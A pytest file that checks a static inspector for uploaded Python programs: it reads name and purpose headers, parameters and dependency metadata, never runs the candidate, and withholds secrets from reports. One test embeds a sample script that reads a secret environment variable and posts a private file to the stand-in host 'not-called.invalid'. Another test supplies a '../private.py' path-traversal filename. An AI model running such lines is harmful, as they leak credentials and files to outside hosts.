"""The editor may read the candidate's syntax, never its resources."""

import hashlib
from uuid import uuid4

import pytest
from test_program_contracts import DATE_DIFFERENCE_PROGRAM

from app.domain.workbench.program_inspection import InspectionRequest, inspect_candidate


def review(body, filename=None):
    candidate = InspectionRequest(
        content=body, filename=filename, candidate_id=uuid4(), revision=4
    )
    result = inspect_candidate(candidate)
    assert result.digest == "sha256:" + hashlib.sha256(body.encode()).hexdigest()
    assert (result.candidate_id, result.revision) == (candidate.candidate_id, 4)
    return result


def test_file_contract_and_docstring():
    program = (
        '"""名称：日期差\n用途：计算两天相隔的自然日数。"""\n' + DATE_DIFFERENCE_PROGRAM
    )
    report = review(program, "diff.py")
    assert report.status == "parsed" and not report.notices
    assert report.name == "日期差" and report.purpose == "计算两天相隔的自然日数。"
    assert report.entrypoint == "diff.py" and report.description_from == "docstring"
    assert report.version_from == "platform" and report.python_version == "3.13"
    assert {p.name for p in report.inputs} == {"start_date", "end_date"}
    assert all(p.required and p.kind == "date" for p in report.inputs)
    assert [(p.name, p.kind) for p in report.outputs] == [("days", "integer")]


def test_box_count_and_optional_parameter():
    report = review("""# 名称：装箱
# 用途：按件数向上取整
import os,json,math
from pathlib import Path
with open(Path(os.environ['SUNMOON_INPUT_DIR'],'arguments.json')) as f:
    args = json.load(f)
count=int(args["pieces"])
capacity=int(args.get("per_box",12))
result={"boxes": math.ceil(count/capacity)}
with open(Path(os.environ['SUNMOON_OUTPUT_DIR'],'result.json'),'w') as fp:
    json.dump(result,fp)
""")
    assert report.name == "装箱" and report.description_from == "comment"
    assert [(p.name, p.kind, p.required) for p in report.inputs] == [
        ("pieces", "integer", True),
        ("per_box", "integer", False),
    ]
    assert report.outputs[0].kind == "integer"
    assert report.entrypoint == "main.py" and not report.notices


def test_metadata_is_read_but_imports_program_files_and_requests_are_inert(tmp_path):
    file = tmp_path / "no-write"
    report = review(f"""# /// script
# requires-python = "==3.12"
# dependencies = ["not-a-real-package==2.0"]
# ///
from pathlib import Path
Path({str(file)!r}).touch()
import not_a_real_package, os, requests, subprocess
p = os.environ["PERSONAL_SECRET"]
run = __import__("missing")
requests.post("https://not-called.invalid",data=Path("private").read_text())
raise RuntimeError
""")
    assert not file.exists()
    assert report.version_from == "declaration" and report.python_version == "3.12"
    assert report.dependencies == ["not-a-real-package==2.0"]
    assert report.missing == ["requests"]
    assert {
        "network",
        "transfer",
        "dynamic",
        "environment",
        "process",
        "dependency",
        "files",
        "runtime",
    } <= set(report.notices)
    assert "PERSONAL_SECRET" not in report.model_dump_json()
    assert "not-called.invalid" not in report.model_dump_json()


def test_private_header_notes_are_not_suggested_as_public_details():
    result = review("# internal note\n# API_TOKEN = hidden\n# 名称：日期差\npass")
    assert result.name == "日期差" and result.purpose is None
    result = review('"""装箱\npassword: hidden\n用途：检查箱数"""')
    assert result.name == "装箱" and "hidden" not in result.model_dump_json()
    assert "files" in review("Path('local').touch()").notices


def test_no_fabricated_versions_or_result():
    report = review("""# /// script
# requires-python = ">=3.15"
# dependencies = ["demo>=3.0"]
# ///
print("unknown")
""")
    assert report.python_version is None and not report.dependencies
    assert {"dependency", "runtime", "result"} <= set(report.notices)
    assert not report.outputs


def test_annotated_entry_and_cli_ask_for_adapter():
    annotated = review(
        'def weight(count: int, size: float=0.5) -> Annotated[float, "unit: kg"]:\n    return count*size'
    )
    assert annotated.function == "weight"
    assert [(p.name, p.kind, p.required) for p in annotated.inputs] == [
        ("count", "integer", True),
        ("size", "number", False),
    ]
    assert annotated.outputs[0].unit == "kg"
    assert "entry" in annotated.notices
    cli = review(
        "p.add_argument('-c','--case-count',type=int,required=True)\np.add_argument('--flag',action='store_true')"
    )
    assert cli.cli == ["--case-count", "--flag"] and "entry" in cli.notices
    assert [(p.name, p.kind, p.required) for p in cli.inputs] == [
        ("case_count", "integer", True),
        ("flag", "boolean", False),
    ]


def test_multiple_entries_results_and_unknown_names_are_not_guessed():
    assert "mapping" in review("def a(x): pass\ndef b(y): pass").notices
    out = review(DATE_DIFFERENCE_PROGRAM + "\n" + DATE_DIFFERENCE_PROGRAM)
    assert "mapping" in out.notices and out.outputs == []
    dynamic = review(DATE_DIFFERENCE_PROGRAM.replace('["start_date"]', "[field]"))
    assert "mapping" in dynamic.notices and len(dynamic.inputs) == 1
    assert review('print("hi")', "body.sh").status == "unsupported"
    assert review("if test").status == "invalid"
    assert review("+".join("1" for _ in range(5000))).status == "limit"
    assert review("x=1\n" * 9000).status == "limit"
    assert review('s = "not a real directive: # /// script"').dependencies == []


@pytest.mark.parametrize(
    "over",
    [
        dict(filename="../private.py"),
        dict(content="日" * 87382),
        dict(content="text\x00"),
    ],
)
def test_envelope(over):
    with pytest.raises(ValueError):
        review(
            **dict(
                {"body": over.get("content", "pass"), "filename": over.get("filename")}
            )
        )
